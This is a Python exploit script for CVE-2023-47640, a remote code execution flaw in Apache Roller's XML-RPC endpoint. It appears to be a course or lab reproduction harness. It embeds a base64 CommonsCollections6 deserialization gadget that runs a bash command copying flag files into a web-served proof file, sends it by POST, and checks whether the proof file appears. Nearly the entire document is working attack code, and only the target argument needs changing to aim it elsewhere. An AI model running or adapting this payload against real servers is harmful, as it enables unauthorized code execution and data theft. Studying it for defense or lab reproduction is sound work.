#!/usr/bin/env python3
"""
CVE-2023-47640 — Apache Roller XML-RPC Deserialization RCE
Gadget family C: CommonsCollections6
  HashSet → HashMap.put → TiedMapEntry.hashCode → LazyMap.get
  → ChainedTransformer → InvokerTransformer → Runtime.exec()

Distinct from both family A and B:
  - Entry:   HashSet.readObject  (vs PriorityQueue in CBu1, BadAttrValExp in CC5)
  - Trigger: hashCode()          (vs compare() in CBu1, toString() in CC5)
  - Same Transformer sink as CC5, different deserialization trigger path

Precomputed gadget — network-only, no docker exec, no runtime ysoserial.
Shell payload: cat /flag*.txt > /usr/local/tomcat/webapps/proof/gadgetC.txt

Authorized, course-only, loopback-only.
"""

import base64
import os
import sys
import time
import urllib.request
import urllib.error

GADGET_B64 = (
    "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAAAI/QAAAAAAAAXNyADRv"
    "cmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMua2V5dmFsdWUuVGllZE1hcEVudHJ5iq3SmznB"
    "H9sCAAJMAANrZXl0ABJMamF2YS9sYW5nL09iamVjdDtMAANtYXB0AA9MamF2YS91dGlsL01hcDt4"
    "cHQAA2Zvb3NyACpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMubWFwLkxhenlNYXBu5ZSC"
    "nnkQlAMAAUwAB2ZhY3Rvcnl0ACxMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5z"
    "Zm9ybWVyO3hwc3IAOm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5DaGFp"
    "bmVkVHJhbnNmb3JtZXIwx5fsKHqXBAIAAVsADWlUcmFuc2Zvcm1lcnN0AC1bTG9yZy9hcGFjaGUv"
    "Y29tbW9ucy9jb2xsZWN0aW9ucy9UcmFuc2Zvcm1lcjt4cHVyAC1bTG9yZy5hcGFjaGUuY29tbW9u"
    "cy5jb2xsZWN0aW9ucy5UcmFuc2Zvcm1lcju9Virx2DQYmQIAAHhwAAAABXNyADtvcmcuYXBhY2hl"
    "LmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuQ29uc3RhbnRUcmFuc2Zvcm1lclh2kBFBArGU"
    "AgABTAAJaUNvbnN0YW50cQB+AAN4cHZyABFqYXZhLmxhbmcuUnVudGltZQAAAAAAAAAAAAAAeHBz"
    "cgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkludm9rZXJUcmFuc2Zv"
    "cm1lcofo/2t7fM44AwADWwAFaUFyZ3N0ABNbTGphdmEvbGFuZy9PYmplY3Q7TAALaU1ldGhvZE5h"
    "bWV0ABJMamF2YS9sYW5nL1N0cmluZztbAAtpUGFyYW1UeXBlc3QAEltMamF2YS9sYW5nL0NsYXNz"
    "O3hwdXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAAAnQACmdldFJ1bnRpbWV1"
    "cgASW0xqYXZhLmxhbmcuQ2xhc3M7qxbXrsvNWpkCAAB4cAAAAAB0AAlnZXRNZXRob2R1cQB+ABsA"
    "AAACdnIAEGphdmEubGFuZy5TdHJpbmeg8KQ4ejuzQgIAAHhwdnEAfgAbeHNxAH4AE3VxAH4AGAAA"
    "AAJwdXEAfgAYAAAAAHQABmludm9rZXVxAH4AGwAAAAJ2cgAQamF2YS5sYW5nLk9iamVjdAAAAAAA"
    "AAAAAAAAeHB2cQB+ABh4c3EAfgATdXIAE1tMamF2YS5sYW5nLlN0cmluZzut0lbn6R17RwIAAHhw"
    "AAAAAXQAcGJhc2ggLWMge2VjaG8sWTJGMElDOW1iR0ZuS2k1MGVIUWdQaUF2ZFhOeUwyeHZZMkZz"
    "TDNSdmJXTmhkQzkzWldKaGNIQnpMM0J5YjI5bUwyZGhaR2RsZEVNdWRIaDB9fHtiYXNlNjQsLWR9"
    "fGJhc2h0AARleGVjdXEAfgAbAAAAAXEAfgAgeHNxAH4AD3NyABFqYXZhLmxhbmcuSW50ZWdlchLi"
    "oKT3gYc4AgABSQAFdmFsdWV4cgAQamF2YS5sYW5nLk51bWJlcoaslR0LlOCLAgAAeHAAAAABc3IA"
    "EWphdmEudXRpbC5IYXNoTWFwBQfawcMWYNEDAAJGAApsb2FkRmFjdG9ySQAJdGhyZXNob2xkeHA/"
    "QAAAAAAAAHcIAAAAEAAAAAB4eHg="
)

PROOF_SUFFIX = "/proof/gadgetC.txt"
XMLRPC_SUFFIX = "/roller-services/xmlrpc"


def _build_body(payload_b64: str) -> bytes:
    return (
        '<?xml version="1.0"?>'
        '<methodCall xmlns:ex="http://ws.apache.org/xmlrpc/namespaces/extensions">'
        "<methodName>x</methodName>"
        "<params><param><value>"
        f"<ex:serializable>{payload_b64}</ex:serializable>"
        "</value></param></params>"
        "</methodCall>"
    ).encode()


def _post(url: str, body: bytes) -> str:
    req = urllib.request.Request(
        url, data=body, headers={"Content-Type": "text/xml"}, method="POST",
    )
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.read().decode(errors="replace")


def _get(url: str, retries: int = 4, delay: float = 2.0) -> str | None:
    for i in range(retries):
        try:
            with urllib.request.urlopen(url, timeout=10) as resp:
                if resp.status == 200:
                    return resp.read().decode().strip()
        except urllib.error.HTTPError:
            pass
        if i < retries - 1:
            time.sleep(delay)
    return None


def main() -> None:
    target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"
    expected_flag = os.environ.get("ARES_RUN_FLAG", "")

    xmlrpc_url = target.rstrip("/") + XMLRPC_SUFFIX
    proof_url = target.rstrip("/") + PROOF_SUFFIX

    print("[*] gadget: CommonsCollections6")
    print("[*] chain:  HashSet -> HashMap.put -> TiedMapEntry.hashCode -> LazyMap.get")
    print("[*]         -> ChainedTransformer -> InvokerTransformer -> Runtime.exec()")
    print(f"[*] target: {xmlrpc_url}")

    body = _build_body(GADGET_B64)
    print(f"[*] sending {len(body)} byte XML-RPC request")
    _post(xmlrpc_url, body)

    print(f"[*] checking proof at {proof_url}")
    content = _get(proof_url)

    if content is None:
        print("[-] proof file not served")
        print("not_reproduced")
        sys.exit(1)

    if expected_flag and expected_flag.strip() in content:
        print("[+] flag value matches ARES_RUN_FLAG")
    elif expected_flag:
        print("[-] proof file served but flag mismatch")
        print("not_reproduced")
        sys.exit(1)
    else:
        print("[+] proof file served (no ARES_RUN_FLAG to compare)")

    print("reproduced")


if __name__ == "__main__":
    main()
